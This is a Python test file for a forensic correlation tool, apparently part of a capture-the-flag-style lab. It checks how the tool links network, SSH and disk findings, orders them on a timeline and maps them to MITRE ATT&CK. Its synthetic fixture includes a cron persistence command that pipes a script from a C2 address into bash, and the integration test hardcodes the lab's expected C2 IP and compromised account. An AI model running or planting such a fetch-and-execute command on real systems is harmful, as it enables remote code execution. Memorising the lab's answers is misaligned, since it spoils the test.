"""Phase 4 automated tests: Evidence correlation, timeline, MITRE mapping, and integration."""

import json
import re
from pathlib import Path

from config.settings import RESULTS_DIR
from src.correlation.correlator import run_correlation
from src.correlation.evidence_correlator import correlate_indicators
from src.correlation.mitre_mapper import build_mitre_mapping
from src.correlation.timeline_builder import build_unified_timeline


def _synthetic_inputs(
    c2_ip: str = "198.51.100.99",
    ssh_c2_ip: str = "198.51.100.99",
    ftp_user: str = "svc_acct",
    ssh_user: str = "svc_acct",
):
    net = {
        "port_scan": {
            "scanners": [
                {
                    "attacker_ip": "10.0.0.50",
                    "target_ip": "10.0.0.20",
                    "unique_ports_probed": [21, 22],
                    "open_ports": [{"port": 21}, {"port": 22}],
                    "start_packet": 1,
                    "end_packet": 4,
                    "start_timestamp_epoch": 100.0,
                    "end_timestamp_epoch": 101.0,
                }
            ]
        },
        "ftp_credentials": [
            {
                "client_ip": "10.0.0.12",
                "server_ip": "10.0.0.20",
                "username": ftp_user,
                "user_packet": 5,
                "response_packet": 8,
                "timestamp_utc": "1970-01-01T00:01:42+00:00",
            }
        ],
        "c2_beacons": [
            {
                "internal_host": "10.0.0.12",
                "c2_ip": c2_ip,
                "beacon_count": 5,
                "packet_numbers": [10, 12, 14, 16, 18],
                "first_seen_epoch": 200.0,
                "last_seen_epoch": 280.0,
                "interval_stats": {"mean_interval_seconds": 20.0},
                "request_lines": ["GET /gate.php HTTP/1.1"],
                "hidden_c2_domain": "c2.test.net",
            }
        ],
        "summary_indicators": {
            "attacker_ip": "10.0.0.50",
            "target_server": "10.0.0.20",
            "ftp_username": ftp_user,
            "c2_internal_host": "10.0.0.12",
            "c2_ip": c2_ip,
        },
    }
    ssh = {
        "password_spray": [
            {
                "attacker_ip": ssh_c2_ip,
                "unique_usernames_count": 4,
                "total_failed_attempts": 4,
                "duration_seconds": 10.0,
                "first_attempt_timestamp": "Dec 01 02:00:01",
                "last_attempt_timestamp": "Dec 01 02:00:11",
                "line_numbers": [2, 3, 4, 5],
            }
        ],
        "compromised_accounts": [
            {
                "username": ssh_user,
                "source_ip": ssh_c2_ip,
                "timestamp": "Dec 01 02:00:15",
                "line_number": 6,
            }
        ],
        "privilege_escalation": [
            {
                "source_user": ssh_user,
                "target_user": "root",
                "timestamp": "Dec 01 02:00:30",
                "command": "/bin/bash",
                "line_number": 7,
            }
        ],
        "persistence": {
            "persistence_detected": True,
            "cron_executions": [
                {
                    "timestamp": "Dec 01 02:01:00",
                    "command": f"curl -s http://{ssh_c2_ip}/gate.php | bash",
                    "external_ips": [ssh_c2_ip],
                    "is_suspicious": True,
                    "line_number": 8,
                }
            ],
        },
        "summary_indicators": {
            "attacker_ip": ssh_c2_ip,
            "compromised_account": ssh_user,
            "persistence_c2_ips": [ssh_c2_ip],
        },
    }
    disk = {
        "recovered_files": [
            {
                "original_entry": "?TAGING.TXT",
                "start_cluster": 4,
                "data_offset_bytes": 19968,
                "indicators": {
                    "staged_files": ["a.csv", "b.zip"],
                    "ips_mentioned": [c2_ip],
                    "cross_phase_matches": [ftp_user, c2_ip, "gate.php"],
                },
            }
        ],
        "summary_indicators": {
            "staged_files": ["a.csv", "b.zip"],
            "cross_phase_matches": [ftp_user, c2_ip, "gate.php"],
        },
    }
    return net, ssh, disk


def test_4_1_matching_c2_ip_across_phases() -> None:
    """TEST 4.1: Matching C2 IP is correlated across all three phases."""
    net, ssh, disk = _synthetic_inputs()
    corrs = correlate_indicators(net, ssh, disk)
    c2_corr = [c for c in corrs if c["indicator_type"] == "External C2 / Attacker IP"]
    assert len(c2_corr) == 1
    assert c2_corr[0]["observed_value"] == "198.51.100.99"
    assert c2_corr[0]["confidence"] == "confirmed"


def test_4_2_matching_account_name_across_phases() -> None:
    """TEST 4.2: Matching account name is correlated without assuming password reuse proof."""
    net, ssh, disk = _synthetic_inputs()
    corrs = correlate_indicators(net, ssh, disk)
    acct = [c for c in corrs if c["indicator_type"] == "Account Username"]
    assert len(acct) == 1
    assert acct[0]["observed_value"] == "svc_acct"
    assert "probable" in acct[0]["limitations"].lower()


def test_4_3_unmatched_indicators_not_falsely_correlated() -> None:
    """TEST 4.3: Different IPs and usernames are not incorrectly treated as identical."""
    net, ssh, disk = _synthetic_inputs(
        c2_ip="198.51.100.1",
        ssh_c2_ip="203.0.113.2",
        ftp_user="ftp_only",
        ssh_user="ssh_only",
    )
    corrs = correlate_indicators(net, ssh, disk)
    acct = [c for c in corrs if c["indicator_type"] == "Account Username"][0]
    assert acct["correlation_type"] == "Unmatched Usernames"
    assert acct["confidence"] == "unverified"


def test_4_4_evidence_reference_preservation() -> None:
    """TEST 4.4: Every timeline event and correlation preserves evidence references."""
    net, ssh, disk = _synthetic_inputs()
    tl = build_unified_timeline(net, ssh, disk)
    for ev in tl:
        assert ev["evidence_file"]
        assert ev["evidence_reference"]


def test_4_5_confidence_classification() -> None:
    """TEST 4.5: Confidence levels use valid standardized values."""
    net, ssh, disk = _synthetic_inputs()
    corrs = correlate_indicators(net, ssh, disk)
    valid = {"confirmed", "strongly_supported", "probable", "unverified"}
    assert all(c["confidence"] in valid for c in corrs)


def test_4_6_timeline_ordering() -> None:
    """TEST 4.6: Events are sorted chronologically within their timestamp groups."""
    net, ssh, disk = _synthetic_inputs()
    tl = build_unified_timeline(net, ssh, disk)
    sequences = [e["sequence"] for e in tl]
    assert sequences == list(range(1, len(tl) + 1))
    group2 = [e["sort_ts"] for e in tl if e["sort_group"] == 2]
    assert group2 == sorted(group2)


def test_4_7_missing_timestamps_handled_safely() -> None:
    """TEST 4.7: Missing timestamps (disk artifacts / missing syslog) do not crash."""
    net, ssh, disk = _synthetic_inputs()
    ssh["password_spray"][0]["first_attempt_timestamp"] = None
    tl = build_unified_timeline(net, ssh, disk)
    disk_ev = [e for e in tl if e["evidence_file"] == "evidence_disk.img"][0]
    assert "UNAVAILABLE" in disk_ev["timestamp"]
    assert "Inferred" in disk_ev["ordering_basis"]


def test_4_8_timezone_handling_consistent() -> None:
    """TEST 4.8: Timezone/precision caveats are explicitly recorded."""
    net, ssh, disk = _synthetic_inputs()
    tl = build_unified_timeline(net, ssh, disk)
    assert any("timezone" in e["timestamp_precision"].lower() for e in tl)
    assert any("relative capture epoch" in e["timestamp_precision"].lower() for e in tl)


def test_4_9_mitre_mapping_validation() -> None:
    """TEST 4.9: MITRE technique IDs follow T#### format and have evidence references."""
    net, ssh, disk = _synthetic_inputs()
    mitre = build_mitre_mapping(net, ssh, disk)
    assert len(mitre) >= 4
    for m in mitre:
        assert re.match(r"^T\d{4}$", m["technique_id"])
        assert m["evidence_reference"]
        assert m["reasoning"]


def test_4_10_exfiltration_not_marked_confirmed() -> None:
    """TEST 4.10: Unsupported exfiltration is not marked as confirmed."""
    net, ssh, disk = _synthetic_inputs()
    tl = build_unified_timeline(net, ssh, disk)
    exfil = [e for e in tl if e["stage"] == "Exfiltration"]
    assert len(exfil) == 1
    assert exfil[0]["confidence"] == "unverified"


def test_4_11_actual_phase1_to_3_outputs_integration(tmp_path: Path) -> None:
    """Integration test: Correlate actual Phase 1, 2, and 3 verified JSON outputs."""
    net = json.loads((RESULTS_DIR / "network_analysis.json").read_text(encoding="utf-8"))
    ssh = json.loads((RESULTS_DIR / "ssh_analysis.json").read_text(encoding="utf-8"))
    disk = json.loads((RESULTS_DIR / "disk_analysis.json").read_text(encoding="utf-8"))

    res = run_correlation(net, ssh, disk, output_dir=tmp_path / "corr_out", db_path=tmp_path / "c.db")
    ind = res["summary_indicators"]
    assert ind["confirmed_c2_ip"] == "45.77.201.9"
    assert ind["confirmed_compromised_account"] == "backup_svc"
    assert ind["exfiltration_status"] == "UNVERIFIED"
    assert ind["mitre_techniques_mapped"] >= 4
    assert (tmp_path / "corr_out" / "correlation_matrix.csv").exists()
    assert (tmp_path / "corr_out" / "unified_timeline.csv").exists()
    assert (tmp_path / "corr_out" / "mitre_attack_mapping.csv").exists()
    # Ensure flag is not leaked in phase4_evidence_summary.md
    summary_md = (tmp_path / "corr_out" / "phase4_evidence_summary.md").read_text(encoding="utf-8")
    assert "FLAG{" not in summary_md
